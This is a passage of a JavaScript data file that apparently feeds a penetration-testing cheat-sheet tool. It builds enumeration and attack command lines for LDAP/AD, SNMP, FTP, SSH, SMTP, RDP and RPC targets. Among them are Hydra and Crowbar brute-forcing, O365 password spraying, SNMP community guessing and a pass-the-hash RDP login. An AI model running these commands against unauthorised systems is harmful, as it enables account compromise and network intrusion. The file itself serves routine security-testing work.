                variants: [
                    { name: 'Anonymous Bind', cmd: (ip) => `ldapsearch -x -h ${ip} -s base namingcontexts` },
                    { name: 'Dump All', cmd: (ip) => `ldapsearch -x -h ${ip} -b "DC=domain,DC=local"` },
                    { name: 'With Creds', cmd: (ip) => `ldapsearch -x -h ${ip} -D "CN=user,DC=domain,DC=local" -w password -b "DC=domain,DC=local"` },
                    { name: 'Find Users', cmd: (ip) => `ldapsearch -x -h ${ip} -b "DC=domain,DC=local" "(objectClass=user)"` },
                    { name: 'Find Computers', cmd: (ip) => `ldapsearch -x -h ${ip} -b "DC=domain,DC=local" "(objectClass=computer)"` },
                    { name: 'Find Groups', cmd: (ip) => `ldapsearch -x -h ${ip} -b "DC=domain,DC=local" "(objectClass=group)"` },
                ]
            },
            {
                id: 'bloodhound',
                name: 'BloodHound',
                description: 'Active Directory attack path analyzer',
                generateCommand: (ip) => `bloodhound-python -d domain.local -u username -p password -ns ${ip} -c all`,
                variants: [
                    { name: 'All Data', cmd: (ip) => `bloodhound-python -d domain.local -u username -p password -ns ${ip} -c all` },
                    { name: 'DCOnly', cmd: (ip) => `bloodhound-python -d domain.local -u username -p password -ns ${ip} -c DCOnly` },
                    { name: 'Group', cmd: (ip) => `bloodhound-python -d domain.local -u username -p password -ns ${ip} -c Group` },
                ]
            },
        ]
    },
    {
        id: 'snmp',
        name: 'SNMP Enumeration',
        icon: '📡',
        tools: [
            {
                id: 'snmpwalk',
                name: 'Snmpwalk',
                description: 'Query an SNMP entity for information using GETNEXT requests',
                generateCommand: (ip) => `snmpwalk -c public -v2c ${ip}`,
                variants: [
                    { name: 'Enumeration', cmd: (ip) => `snmpwalk -c public -v2c ${ip}` },
                    { name: 'v3 (AuthNoPriv)', cmd: (ip) => `snmpwalk -v 3 -u USER -l authNoPriv -a MD5 -A PASSWORD ${ip}` },
                    { name: 'Common OIDs', cmd: (ip) => `snmpwalk -v 2c -c public ${ip} 1.3.6.1.2.1.1` },
                ]
            },
            {
                id: 'snmpcheck',
                name: 'Snmp-check',
                description: 'Open source SNMP enumerator',
                generateCommand: (ip) => `snmp-check ${ip}`,
                variants: [
                    { name: 'Basic', cmd: (ip) => `snmp-check ${ip}` },
                    { name: 'With Community', cmd: (ip) => `snmp-check -c public ${ip}` },
                    { name: 'Full Enum', cmd: (ip) => `snmp-check -t 5 -r 3 ${ip}` },
                ]
            },
            {
                id: 'onesixtyone',
                name: 'Onesixtyone',
                description: 'Fast SNMP community string brute-forcer',
                generateCommand: (ip) => `onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp-subs.txt ${ip}`,
                variants: [
                    { name: 'Scan IP', cmd: (ip) => `onesixtyone -c public ${ip}` },
                    { name: 'Brute Force', cmd: (ip) => `onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt ${ip}` },
                ]
            },
        ]
    },
    {
        id: 'ftp',
        name: 'FTP Enumeration',
        icon: '📂',
        tools: [
            {
                id: 'ftp-client',
                name: 'FTP Client',
                description: 'Standard FTP client for connecting to servers',
                generateCommand: (ip) => `ftp ${ip}`,
                variants: [
                    { name: 'Connect', cmd: (ip) => `ftp ${ip}` },
                    { name: 'Netcat Connect', cmd: (ip) => `nc -v ${ip} 21` },
                ]
            },
            {
                id: 'ftp-nmap',
                name: 'FTP Nmap Scripts',
                description: 'Nmap scripts for FTP enumeration',
                generateCommand: (ip) => `nmap --script ftp-* -p 21 ${ip}`,
                variants: [
                    { name: 'Anonymous', cmd: (ip) => `nmap --script ftp-anon -p 21 ${ip}` },
                    { name: 'Basic Enum', cmd: (ip) => `nmap --script ftp-anon,ftp-syst,ftp-vsftpd-backdoor -p 21 ${ip}` },
                    { name: 'Brute Force', cmd: (ip) => `nmap --script ftp-brute --script-args userdb=users.txt,passdb=pass.txt -p 21 ${ip}` },
                ]
            },
            {
                id: 'hydra-ftp',
                name: 'Hydra FTP',
                description: 'FTP login brute-forcer',
                generateCommand: (ip) => `hydra -l admin -P /usr/share/wordlists/rockyou.txt ftp://${ip}`,
                variants: [
                    { name: 'User + Passlist', cmd: (ip) => `hydra -l admin -P /usr/share/wordlists/rockyou.txt ftp://${ip}` },
                    { name: 'List + Passlist', cmd: (ip) => `hydra -L users.txt -P passwords.txt ftp://${ip} -V` },
                ]
            },
        ]
    },
    {
        id: 'ssh',
        name: 'SSH Enumeration',
        icon: '🔑',
        tools: [
            {
                id: 'ssh-audit',
                name: 'SSH-audit',
                description: 'SSH server auditing (security/hardening check)',
                generateCommand: (ip) => `ssh-audit ${ip}`,
                variants: [
                    { name: 'Basic', cmd: (ip) => `ssh-audit ${ip}` },
                    { name: 'JSON Output', cmd: (ip) => `ssh-audit -j ${ip}` },
                ]
            },
            {
                id: 'ssh-nmap',
                name: 'SSH Nmap Scripts',
                description: 'Nmap scripts for SSH enumeration',
                generateCommand: (ip) => `nmap --script ssh2-enum-algos,ssh-hostkey,ssh-auth-methods -p 22 ${ip}`,
                variants: [
                    { name: 'Auth Methods', cmd: (ip) => `nmap --script ssh-auth-methods -p 22 ${ip}` },
                    { name: 'Enum Algos', cmd: (ip) => `nmap --script ssh2-enum-algos -p 22 ${ip}` },
                ]
            },
        ]
    },
    {
        id: 'smtp',
        name: 'SMTP Enumeration',
        icon: '📧',
        tools: [
            {
                id: 'smtp-user-enum',
                name: 'Smtp-user-enum',
                description: 'User enumeration via VRFY/EXPN/RCPT',
                generateCommand: (ip) => `smtp-user-enum -M VRFY -U /usr/share/wordlists/metasploit/unix_users.txt -t ${ip}`,
                variants: [
                    { name: 'VRFY Enum', cmd: (ip) => `smtp-user-enum -M VRFY -U users.txt -t ${ip}` },
                    { name: 'RCPT Enum', cmd: (ip) => `smtp-user-enum -M RCPT -U users.txt -t ${ip}` },
                    { name: 'EXPN Enum', cmd: (ip) => `smtp-user-enum -M EXPN -U users.txt -t ${ip}` },
                ]
            },
            {
                id: 'swaks',
                name: 'Swaks',
                description: 'Swiss Army Knife for SMTP',
                generateCommand: (ip) => `swaks --to user@example.com --server ${ip}`,
                variants: [
                    { name: 'Basic Test', cmd: (ip) => `swaks --to user@example.com --from test@example.com --server ${ip}` },
                    { name: 'Auth Test', cmd: (ip) => `swaks --to user@example.com --from test@example.com --server ${ip} --auth PLAIN` },
                ]
            },
            {
                id: 'email-tools',
                name: 'Email Tools',
                description: 'Various tools for attacking email services',
                generateCommand: (ip) => `telnet ${ip} 25`,
                variants: [
                    { name: 'SMTP Telnet', cmd: (ip) => `telnet ${ip} 25` },
                    { name: 'O365 Spray (Enum)', cmd: (ip) => `python3 o365spray.py --enum -U users.txt --domain example.com` },
                    { name: 'O365 Spray (Spray)', cmd: (ip) => `python3 o365spray.py --spray -U usersfound.txt -p 'March2022!' --domain example.com` },
                    { name: 'POP3 Brute', cmd: (ip) => `hydra -L users.txt -p 'Company01!' -f ${ip} pop3` },
                ]
            },
        ]
    },
    {
        id: 'rdp',
        name: 'RDP Enumeration',
        icon: '🖥️',
        tools: [
            {
                id: 'rdp-nmap',
                name: 'RDP Nmap Scripts',
                description: 'Nmap scripts for RDP enumeration',
                generateCommand: (ip) => `nmap --script rdp-enum-encryption,rdp-ntlm-info -p 3389 ${ip}`,
                variants: [
                    { name: 'Detailed Enum', cmd: (ip) => `nmap --script rdp-enum-encryption,rdp-ntlm-info -v -p 3389 ${ip}` },
                    { name: 'Bluekeep Check', cmd: (ip) => `nmap -p 3389 --script rdp-vuln-ms12-020 ${ip}` },
                ]
            },
            {
                id: 'crowbar',
                name: 'Crowbar',
                description: 'Brute-forcing tool that supports RDP',
                generateCommand: (ip) => `crowbar -S rdp -s ${ip}/32 -u admin -C /usr/share/wordlists/rockyou.txt`,
                variants: [
                    { name: 'Basic Brute', cmd: (ip) => `crowbar -S rdp -s ${ip}/32 -U users.txt -C passwords.txt` },
                ]
            },
            {
                id: 'xfreerdp',
                name: 'Xfreerdp',
                description: 'Remote Desktop Protocol (RDP) client',
                generateCommand: (ip) => `xfreerdp /v:${ip} /u:admin /p:password`,
                variants: [
                    { name: 'Pass-The-Hash', cmd: (ip) => `xfreerdp /v:${ip} /u:admin /pth:A9FDFA038C4B75EBC76DC855DD74F0DA` },
                ]
            },
            {
                id: 'rdesktop',
                name: 'Rdesktop',
                description: 'Open source RDP client',
                generateCommand: (ip) => `rdesktop -u admin -p password123 ${ip}`,
                variants: [
                    { name: 'Connect', cmd: (ip) => `rdesktop -u admin -p password123 ${ip}` },
                ]
            },
        ]
    },
    {
        id: 'rpc-nfs',
        name: 'NFS/RPC Enumeration',
        icon: '📁',
        tools: [
            {
                id: 'showmount',
                name: 'Showmount',
                description: 'Show NFS mounts on a server',
                generateCommand: (ip) => `showmount -e ${ip}`,
                variants: [
                    { name: 'List Exports', cmd: (ip) => `showmount -e ${ip}` },
                    { name: 'All Mounts', cmd: (ip) => `showmount -a ${ip}` },
                ]
            },
            {
                id: 'rpcclient',
                name: 'Rpcclient',
                description: 'Tool for executing client side MS-RPC functions',
                generateCommand: (ip) => `rpcclient -U "" -N ${ip}`,
                variants: [
                    { name: 'Anonymous', cmd: (ip) => `rpcclient -U "" -N ${ip} -c "enumdomusers"` },
                    { name: 'Query Info', cmd: (ip) => `rpcclient -U "" -N ${ip} -c "querydominfo"` },
                    { name: 'Enum Shares', cmd: (ip) => `rpcclient -U "" -N ${ip} -c "netshareenum"` },
                ]
            },
            {
                id: 'rpcdump',
                name: 'Rpcdump',
                description: 'Dump the RPC endpoints',
                generateCommand: (ip) => `rpcdump.py ${ip}`,
                variants: [
                    { name: 'Basic Dump', cmd: (ip) => `rpcdump.py ${ip}` },
                ]
            },
        ]
    },
];

// Utility function to get all tools
export const getAllTools = () => {
    return toolCategories.flatMap(category => category.tools);
};

// Utility function to get tool by ID
export const getToolById = (id) => {
    return getAllTools().find(tool => tool.id === id);
};
